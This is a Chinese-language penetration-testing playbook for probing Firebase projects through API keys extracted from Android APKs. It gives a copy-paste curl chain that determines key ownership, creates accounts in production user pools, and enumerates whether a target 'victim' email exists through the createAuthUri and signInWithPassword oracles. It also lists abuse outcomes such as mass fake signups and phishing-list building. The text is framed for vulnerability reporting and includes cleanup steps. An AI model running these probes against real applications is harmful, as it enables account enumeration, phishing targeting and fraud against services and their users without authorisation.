## 判据
1. `GET identitytoolkit.googleapis.com/v1/projects?key=K` → 200 {projectId, authorizedDomains} 定 key 归属（无需 OAuth，无损）。
2. 开放注册：`accounts:signUp` 200 = 开放；400 ADMIN_ONLY_OPERATION = 关闭；400 APPS_CHECK... = App Check 强制。**建号后立即 `accounts:delete`（用其 idToken）回滚，避免污染生产用户池。** 回读用 `accounts:lookup`（传 idToken）确认身份真实落地在生产用户池（返回 users[0].localId / email / emailVerified=false / createdAt），而不是离线伪造 token。
3. 枚举 oracle：`createAuthUri` 返回 `registered:true/false` + `signinMethods`；`signInWithPassword` 错口令 → `INVALID_PASSWORD`(存在) vs `EMAIL_NOT_FOUND`(不存在)；若全部统一 `INVALID_LOGIN_CREDENTIALS` 则 Email Enumeration Protection 已开，停止该路线。
4. 权限画像：`403 API_KEY_SERVICE_BLOCKED` = key 配了 API 白名单（只放行 identitytoolkit/securetoken 一类）；`API has not been used in project` = 该 API 未启用，不代表 key 无效。
5. 数据面：Firestore `403 Missing or insufficient permissions` = 库存在但规则拒绝（未启用会报 API not used）；Storage `Listing objects ... disallowed for rules_version = "1"` = 桶存在且 rules v1；RTDB `.json` 404 = 未开通。
6. IAM 边界：客户端 idToken 调 firebase.googleapis.com/v1beta1/projects / cloudresourcemanager/v1/projects → 401 UNAUTHENTICATED；securetoken 换回的 access_token 实为 id_token（oauth2 tokeninfo 报 invalid_token）。据此不写「接管 GCP 项目」。

## 完整链路（curl，可照抄）

```bash
K=<AIza...>                      # 从 APK strings 取：strings app.apk | grep -oE 'AIza[0-9A-Za-z_-]{35}'
TARGET_EMAIL=<victim@example.com>

# ① key 归属 + 限制面（无损）
curl -s --noproxy '*' "https://identitytoolkit.googleapis.com/v1/projects?key=$K"
# 200 {"projectId":"...","authorizedDomains":["localhost","<proj>.firebaseapp.com"]}

# ② 开放自助注册（无 App Check / 无邮箱验证）
curl -s -X POST "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$K" \
  -H 'Content-Type: application/json' \
  -d '{"email":"probe-<ts>@example.com","password":"Zq7!Wm3#Lt9$","returnSecureToken":true}'
# 200 {"kind":"identitytoolkit#SignupNewUserResponse","idToken":"<JWT>","refreshToken":"...","localId":"..."}

# ③ 回读：证明身份落在生产用户池
curl -s -X POST "https://identitytoolkit.googleapis.com/v1/accounts:lookup?key=$K" \
  -H 'Content-Type: application/json' -d '{"idToken":"<ID_TOKEN>"}'
# 200 users[0]={"localId":"...","email":"probe-...@example.com","emailVerified":false,"createdAt":"..."}

# ④ 枚举判据 A（只读，一发定性）
curl -s -X POST "https://identitytoolkit.googleapis.com/v1/accounts:createAuthUri?key=$K" \
  -H 'Content-Type: application/json' -d "{\"identifier\":\"$TARGET_EMAIL\",\"continueUri\":\"http://localhost\"}"
# 已注册 {"registered":true,"allProviders":["password"],"signinMethods":["password"]}
# 未注册 {"registered":false,"sessionId":"..."}

# ⑤ 枚举判据 B（与 A 互证）
curl -s -X POST "https://identitytoolkit.googleapis.com/v1/accounts:signInWithPassword?key=$K" \
  -H 'Content-Type: application/json' -d "{\"email\":\"$TARGET_EMAIL\",\"password\":\"WrongPass!123\",\"returnSecureToken\":true}"
# 已注册 400 INVALID_PASSWORD ；未注册 400 EMAIL_NOT_FOUND

# ⑥ 清理自建探针（必做）
curl -s -X POST "https://identitytoolkit.googleapis.com/v1/accounts:delete?key=$K" \
  -H 'Content-Type: application/json' -d '{"idToken":"<ID_TOKEN>"}'
# 200 {"kind":"identitytoolkit#DeleteAccountResponse"}
```

idToken 解包（jwt.io 或 python base64url）应看到：`iss=https://securetoken.google.com/<projectId>`、`aud=<projectId>`、`email_verified=false`、`sign_in_provider=password` —— 这是「身份属于该 Firebase 项目」的第三重证据。

## 坑
- 系统代理会让 googleapis 请求异常，统一 `--noproxy '*'`。
- Android 包名/SHA1 限制会返回 "Requests from this Android client application <empty> are blocked"；能 200 就说明没配该限制。
- 不要把「能 signUp」直接升级为「能登录目标业务」——需验证目标后端是否验 aud/iss 后还查业务记录。
- Storage 缺失对象返回 404 而非 403 只是规则未拦读的间接证据，需真实对象路径才可坐实公开读。
- 建号属写操作：逐个 `accounts:delete`，并在报告里写明「已清理」，否则等于在生产用户池留残留。

## 影响定级参考
- 生产认证池开放自助注册 + 无邮箱验证 → 若 APP 后端以 idToken 自动建号/登录，可批量造号套新人奖励、绕过单账号限额与风控画像；同时提供 `aud=<projectId>` 的合法 idToken 给只校验 aud/iss 的第三方系统。
- 未开 Email Enumeration Protection → 无限速邮箱存在性 oracle（两路判据），支撑定向钓鱼名单与账号画像。
- 二者都止步于客户端 SDK 面；GCP IAM、Firestore、Storage 均未拿下时，不要写成「接管云项目」。